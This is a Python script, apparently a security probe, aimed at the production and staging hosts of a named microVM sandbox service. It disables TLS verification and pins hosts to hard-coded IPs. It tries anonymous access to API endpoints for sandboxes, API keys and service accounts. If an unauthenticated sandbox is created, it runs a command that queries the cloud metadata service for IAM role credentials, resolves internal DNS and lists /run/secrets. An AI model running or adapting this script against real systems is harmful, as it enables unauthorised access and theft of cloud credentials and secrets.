#!/usr/bin/env python3
# microvm: anonymous enforcement test on prod + stg (clean egress). No Okta login needed.
import json, time, socket, ssl, urllib.parse, re
from http.client import HTTPSConnection

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
ctx.set_alpn_protocols(["http/1.1"])
ipmap = {}
_real = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _real(ipmap.get(h, h), p, *a, **k)

def http(host, method, path, body=None, ctype=None, extra=None, limit=200000, retries=2):
    last = ""
    for _ in range(retries):
        c = HTTPSConnection(host, 443, timeout=25, context=ctx)
        h = {"Host": host, "User-Agent": UA, "Accept": "*/*"}
        if ctype: h["Content-Type"] = ctype
        if extra: h.update(extra)
        try:
            c.request(method, path, body=body, headers=h)
            r = c.getresponse(); d = r.read(limit); hs = r.getheaders(); c.close()
            return r.status, {k.lower(): v for k, v in hs}, d
        except Exception as e:
            try: c.close()
            except Exception: pass
            last = "%s:%s" % (type(e).__name__, str(e)[:50]); time.sleep(1)
    return None, {"err": last}, b""

def g(t, st, hd, d, n=350):
    print("R %s | %s | ct=%s | loc=%s | err=%s | %s" % (
        t, st, hd.get("content-type", "")[:28], hd.get("location", "")[:180], hd.get("err", ""),
        re.sub(r"\s+", " ", d[:n].decode("utf-8", "replace"))), flush=True)

print("PUBIP", http("ifconfig.me", "GET", "/ip", limit=64)[2].decode().strip(), flush=True)

# ---------- prod ----------
ipmap["microvm.circle.com"] = "3.212.0.93"
st, hd, d = http("microvm.circle.com", "GET", "/api/auth/providers")
g("PROVIDERS", st, hd, d, 300)
st, hd, d = http("microvm.circle.com", "GET", "/api/auth/csrf")
g("CSRF", st, hd, d, 200)
st, hd, d = http("microvm.circle.com", "GET", "/api/auth/session")
g("SESSION", st, hd, d, 200)

for p in ["/api/v1/sandboxes", "/api/v1/images", "/api/v1/api-keys", "/api/v1/service-accounts", "/api/v1/"]:
    st, hd, d = http("microvm.circle.com", "GET", p, extra={"Accept": "application/json"})
    g("ANON GET " + p, st, hd, d, 400)

nm = "health-check-%d" % (int(time.time()) % 10000)
st, hd, d = http("microvm.circle.com", "POST", "/api/v1/sandboxes", json.dumps({"name": nm}).encode(),
                 "application/json", {"Accept": "application/json"})
g("ANON POST /api/v1/sandboxes", st, hd, d, 800)
sid = None
try: sid = json.loads(d).get("id")
except Exception: pass
if sid:
    for _ in range(10):
        time.sleep(2)
        st, hd, d = http("microvm.circle.com", "GET", "/api/v1/sandboxes/" + sid, extra={"Accept": "application/json"})
        try: state = json.loads(d).get("state", "")
        except Exception: state = ""
        print("  state", st, state, flush=True)
        if state == "RUNNING": break
    cmd = ("id; hostname; uname -a; head -4 /etc/os-release; hostname -i; "
           "echo IMDS_ROLE=$(curl -s -m3 http://169.254.169.254/latest/meta-data/iam/security-credentials/); "
           "echo IMDS_AZ=$(curl -s -m3 http://169.254.169.254/latest/meta-data/placement/availability-zone); "
           "echo DNS=$(getent hosts api.circle.internal); echo SECRETS=$(ls /run/secrets 2>/dev/null)")
    for att in range(3):
        st, hd, d = http("microvm.circle.com", "POST", "/api/v1/sandboxes/%s/exec" % sid,
                         json.dumps({"command": cmd}).encode(), "application/json",
                         {"Accept": "text/event-stream"}, limit=200000)
        g("ANON EXEC", st, hd, d, 2500)
        if st == 200: break
        time.sleep(4)
    st, hd, d = http("microvm.circle.com", "POST", "/api/v1/sandboxes/%s/terminate" % sid, b"{}",
                     "application/json", {"Accept": "application/json"})
    g("TERMINATE", st, hd, d, 200)

# ---------- stg: find routing + issuer ----------
for ip in ["44.217.108.0", "18.232.192.50", "18.206.116.244", "54.224.112.200", "3.229.28.179", "3.226.79.75", "3.212.0.93"]:
    ipmap["microvm-stg.circle.com"] = ip
    st, hd, d = http("microvm-stg.circle.com", "GET", "/api/auth/providers", retries=1)
    print("STG providers @%s -> %s %s" % (ip, st, d[:200]), flush=True)
    if st == 200:
        st2, hd2, d2 = http("microvm-stg.circle.com", "POST", "/api/auth/csrf", retries=1)
        g("STG csrf", st2, hd2, d2, 150)
        st3, hd3, d3 = http("microvm-stg.circle.com", "GET", "/api/v1/sandboxes", extra={"Accept": "application/json"}, retries=1)
        g("STG anon sandboxes", st3, hd3, d3, 300)
        break
print("DONE", flush=True)
